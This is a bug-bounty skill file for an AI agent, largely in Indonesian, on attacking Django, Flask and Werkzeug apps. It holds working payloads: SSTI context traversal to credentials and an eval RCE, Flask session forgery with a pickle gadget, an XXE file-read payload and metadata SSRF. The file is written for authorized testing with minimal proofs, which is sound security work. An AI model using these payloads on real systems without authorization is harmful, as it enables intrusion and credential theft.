---
name: hunt-python-web
description: Python web framework hunting (Django / Flask / Werkzeug) — Django template compilation of user input → context traversal (Path → sys.modules → gc → credential) → eval RCE; Flask signed-session secret recovery → pickle.loads RCE; debug mode and Werkzeug console; XML importer XXE. Use when the target runs Django, Flask, Werkzeug, or serves Python-generated pages, cookies, forms, or error pages.
---

# HUNT-PYTHON-WEB — Django / Flask / Werkzeug

> **Fase:** Phase 2 (fingerprint + sink map) → Phase 3 (probe + oracle) →
> Phase 4 (rantai RCE + validasi).
>
> **Pasangan:** `hunt-ssti` (engine matrix), `hunt-session` (cookie/session),
> `hunt-dom` (DOM XSS), `web2-vuln-classes` §9/§13/§24, `security-arsenal`,
> `source-audit` (sink `Template`/`eval`/`pickle`), `hunt-exceptional-conditions`
> (error page sebagai test bench).

## 0. Prinsip

- **Template ≠ HTML escape.** HTML escaping mengubah `<`, `>`, `&`, kutip —
  tetapi `{{ 6|add:7 }}` tetap dievaluasi. Escaping tidak menutup SSTI.
- **Context adalah attack surface.** Di Django, yang berbahaya bukan sintaks
  template, melainkan **objek apa yang terlihat** oleh template. Path, record
  DB, generator, dan `sys.modules` dapat dirantai tanpa menyentuh nama berawalan `_`.
- **Signed ≠ encrypted.** Cookie Flask/Django dapat dibaca siapa pun; yang
  melindungi hanya signature. Bocornya `SECRET_KEY` = integritas session hilang.
- **Proof benign.** `read_text('/etc/hostname')`, `os.getuid()`, `time.sleep(N)`.
  Jangan baca kredensial produksi atau menulis data; berhenti di bukti minimum.
- **Bounded.** Satu request per hipotesis; time-based proof maksimal beberapa
  detik; jangan loop `gc.get_objects()` berkali-kali.

## 1. Fingerprint

| Sinyal | Framework |
|---|---|
| Cookie `sessionid=` + `csrftoken=` / `csrfmiddlewaretoken` | Django |
| Cookie `session=` tiga bagian (`payload.timestamp.sig`) | Flask / itsdangerous |
| Error page `DisallowedHost`, `DEBUG = True`, `TECHNICAL_500` | Django debug |
| `/admin/` + `csrfmiddlewaretoken` | Django admin |
| `Werkzeug/… Python/…` header, `/console` | Werkzeug debugger |
| `__debug__/` toolbar, `djdt` cookie | django-debug-toolbar |
| `Server: gunicorn` / `uvicorn` + Python stack trace | Python app |

```bash
curl -sI https://$TARGET/ | grep -iE 'server|set-cookie|x-powered-by'
curl -s https://$TARGET/does-not-exist-$(date +%s) | grep -iE 'django|flask|werkzeug|traceback|disallowedhost'
```

## 2. Django — sink SSTI dan deteksi

Sink yang sering dipakai:

- Form/error page yang me-render ulang input: `{{ input }}`, `render(request, ..., {'form': form})`.
- Custom template tag yang memanggil `Template(value).render(...)` pada nilai user.
- Email/PDF/report builder, bio/theme/page builder, i18n string.
- `render_to_string()` dengan template dari user.

**Probe benign:**

```django
{{ 6|add:7 }}          → 13        (filter Django; bukan Jinja/Twig)
{% if 1 %}YES{% endif %} → YES
{{ 7|stringformat:"d" }} → 7
```

`{{7*7}}` juga bisa 49 di Django? Django tidak mendukung `*`; gunakan
`|add` sebagai pembeda. Jika `{{ 6|add:7 }}` → `13` dan HTML lain ter-escape,
itu SSTI Django, bukan XSS.

**Error page sebagai test bench:** kirim satu field invalid, lihat apakah
nilai dikembalikan di halaman error. Ubah satu field per request; catat mana
yang masuk ke template dan mana yang hanya di-escape.

## 3. Django — context traversal ke RCE (rantai Formbox)

Pola nyata (Google Formbox, $75k): input user menjadi template; template
melihat objek context yang jauh lebih kaya dari yang dibutuhkan.

### 3.1 Second render

Custom tag library bisa me-render nilai mentah dari parameter lain:

```django
{% load csp_render %}{% render_csp form.data.payload %}
```

`form.data` menyimpan nilai mentah yang dikirim; tag memanggil
`Template(payload).render(context)` — melewati escaping dan memakai context
penuh aplikasi. Cari tag serupa: `render_*`, `safe_*`, `include_raw`.

### 3.2 Context object → file read

Jika context memuat `Path` (mis. direktori template):

```django
{{ form.renderer.engine.engine.dirs.0 }}
{{ form.renderer.engine.engine.dirs.0.parents }}
{{ form.renderer.engine.engine.dirs.0.iterdir }}
```

`Path.read_text()` punya argumen default, jadi Django memanggilnya tanpa
argumen saat nama method dipakai. Untuk file tertentu, cari objek `Path`
yang sudah menunjuk file itu, atau method lain di context yang membacanya.
Jangan mengarang `joinpath('...')` — `joinpath` butuh argumen dan tidak akan
dipanggil otomatis.

### 3.3 Context record → object lain

```django
{{ form_meta.kind }}          → LiveFormDB
{{ form_meta.properties }}    → schema
{{ form_meta.all.get.title }} → record form lain
```

`all()` melakukan query seluruh record; template bisa membaca setting form
lain tanpa access check. Ini **IDOR lewat template**, bukan hanya SSTI.

### 3.4 Generator → sys.modules

`iterdir` mengembalikan generator; generator menyimpan frame; frame menyimpan
global modul:

```django
{{ form.renderer.engine.engine.dirs.0.iterdir }}
{{ form.renderer.engine.engine.dirs.0.iterdir.gi_frame }}
{{ form.renderer.engine.engine.dirs.0.iterdir.gi_frame.f_globals }}
{{ form.renderer.engine.engine.dirs.0.iterdir.gi_frame.f_globals.sys.modules }}
```

Django memblokir nama yang **diawali** `_` dan method `alters_data`.
`gi_frame` dan `f_globals` tidak diawali `_`, jadi lolos. Dari
`sys.modules` kita bisa memilih modul apa pun yang sudah dimuat.

### 3.5 Modul → kredensial → eval

Pola yang terbukti:

1. Loop `sys.modules.items`, cari modul client (mis. `google.cloud.datastore.client`).
2. Panggil `Client`, `transaction`, `begin`, lalu `rollback` — rollback tidak
   mengubah data, tetapi memaksa client me-refresh credential.
3. `gc.get_objects()` → cari objek credential dengan token valid; cetak
   kandidat di antara marker.
4. Source menunjukkan `eval(form_definition)` saat `form_definition_raw`
   kosong → tulis record dengan ekspresi Python → RCE.

Payload RCE harus satu ekspresi (`eval` tidak menerima statement):

```python
(lambda os: (os.getuid(), os.getgid()))(__import__("os"))
```

Proof: tampilkan `uid/gid`, hostname, versi Python. Jangan menulis file,
membuat reverse shell, atau menyentuh data tenant lain.

**Catatan etika:** rantai ini sangat kuat. Hentikan di pembuktian read/`getuid`,
laporkan, jangan eksploitasi lebih jauh.

## 4. Django — session, signing, debug

- Session Django **ditandatangani, tidak dienkripsi**. Siapa pun yang memegang
  cookie bisa membaca isinya (base64/JSON).
- `SECRET_KEY` bocor (debug page, `.env`, source map, repo) → forge session,
  password-reset token, dan signed value lain.
- `DEBUG=True` → stack trace, settings, SQL, environment, `SECRET_KEY`.
- `ALLOWED_HOSTS` error membanjiri halaman dengan host yang dikirim — bisa
  dipakai untuk host-header poisoning (lihat `hunt-host-header`).
- Session serializer: Django modern default JSON; jika app memakai
  `PickleSerializer` lama, cookie bisa menjadi sink deserialization.

## 5. Flask — cookie session → pickle RCE (rantai DevSite)

### 5.1 Anatomi cookie

```
session=<payload>.<timestamp>.<signature>
```

- Tiga bagian; signature HMAC.
- Payload diawali `.` = zlib-compressed.
- JSON berisi `" b"` = Flask menandai nilai `bytes`; base64-decode → pickle.

```python
import base64, json, zlib
payload, ts, sig = cookie.rsplit(".", 2)
raw = base64.urlsafe_b64decode(payload[1:] + "=" * (-len(payload[1:]) % 4))
data = json.loads(zlib.decompress(raw))
```

### 5.2 Secret recovery

Jika cookie memuat OAuth client/secret (atau secret lain), coba secret itu
sebagai `SECRET_KEY`:

```python
import hmac
derived = hmac.digest(secret, b"cookie-session", "sha1")
expected = hmac.digest(derived, f"{payload}.{ts}".encode(), "sha1")
# bandingkan dengan signature cookie
```

Cocok byte-per-byte = signing key ditemukan. Kontrol: ubah 1 karakter
signature (harus ditolak), lalu tanda tangani ulang payload asli (harus diterima).

### 5.3 Forge → pickle

Callback yang memanggil `pickle.loads` pada nilai session adalah sink RCE.
Buat session sendiri:

```python
session = {
    "_permanent": True,
    "google_oauth2_csrf_token": "attacker-chosen",
    "google_oauth2_flow_attacker-chosen": {
        " b": base64.b64encode(attacker_blob).decode()
    },
}
```

`state` juga milik attacker, jadi tidak perlu cocok dengan server.

**Proof time-based (tanpa command):**

```python
class Sleep:
    def __init__(self, seconds): self.seconds = seconds
    def __reduce__(self): return (time.sleep, (self.seconds,))
```

Kirim `sleep(0/3/5/8)`, ukur durasi response. Kontrol wajib:

| Kontrol | Harapan |
|---|---|
| Tanpa cookie | `Invalid request` |
| Signature diubah 1 byte | `Invalid request` |
| Signature valid, flow key tidak ada | `Invalid request state` |
| Signature valid, payload sleep | delay = N detik |

## 6. Werkzeug debugger

- `/console` terbuka = interactive Python console → RCE.
- PIN dihitung dari machine-id, MAC, user, path; jangan brute force.
- Cek `__debugger__`, `?__debugger__=yes&cmd=resource&f=...`.
- Jika hanya stack trace, itu information disclosure; eskalasi butuh console.

## 7. XXE di XML importer (cross-framework)

Framework Python sering memakai `lxml`/`xml.etree` dengan entity enabled.
Pola nyata (Tolgee, Java) berlaku juga untuk importer Python:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE resources [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<resources>
  <string name="test_key">&xxe;</string>
</resources>
```

- Upload ke import translation/config/Office XML.
- `http://169.254.169.254/...` untuk SSRF metadata.
- Proof: tampilkan `/etc/passwd` atau `/etc/hostname`; jangan baca
  `/proc/self/environ` kecuali perlu (bisa berisi kredensial).

## 8. Checklist per endpoint

- [ ] Fingerprint Django/Flask/Werkzeug dari cookie, error, header.
- [ ] Cari sink template: error page, custom tag, email/PDF, `render_to_string`.
- [ ] Probe `{{ 6|add:7 }}` dan `{% if 1 %}`; pastikan bukan CSTI.
- [ ] Jika Django: map objek context (Path, record, generator).
- [ ] Eskalasi read → `sys.modules` → credential hanya seperlunya.
- [ ] Jika Flask: decode cookie, cek secret, verifikasi signature offline.
- [ ] Jika ada `pickle.loads`: proof time-based + 4 kontrol.
- [ ] Cek `/console`, `DEBUG=True`, `SECRET_KEY` leak.
- [ ] Cek XML importer untuk XXE (file read/OOB).
- [ ] `urlopen(<input>)` dengan URI `data:` → CRLF di mediatype menyuntik header
      (CVE-2025-15282; `hunt-ssrf` §3b); output ke pdfkit → meta `pdfkit-*` = argumen CLI.
- [ ] Catat di `PROBES.md`, `INJECTION-MAP.md`; simpan request/response.
- [ ] Berhenti di proof minimum; jangan eksploitasi data produksi.

## 9. Sumber

- Simon Koeck, “How I Found an RCE on www.google.com” (Formbox, Django
  template → context traversal → Datastore → eval), 2026-12-07 —
  <https://simonkoeck.com/writeups/google-formbox-django-template-rce>
- Simon Koeck, “How I Found a $90,000 Remote Code Execution Vulnerability in
  Google” (Flask signed cookie → pickle RCE), 2026-10-12 —
  <https://simonkoeck.com/writeups/google-devsite-flask-session-pickle-rce>
- Simon Koeck, “Reading /etc/passwd via Translation Upload in Tolgee” (XXE),
  2026-04-07 — <https://simonkoeck.com/writeups/tolgee-xxe-translation-import>
- Ringkasan lengkap + peta fase: `../bughunt-core/resources/field-tips-2026-12.md`
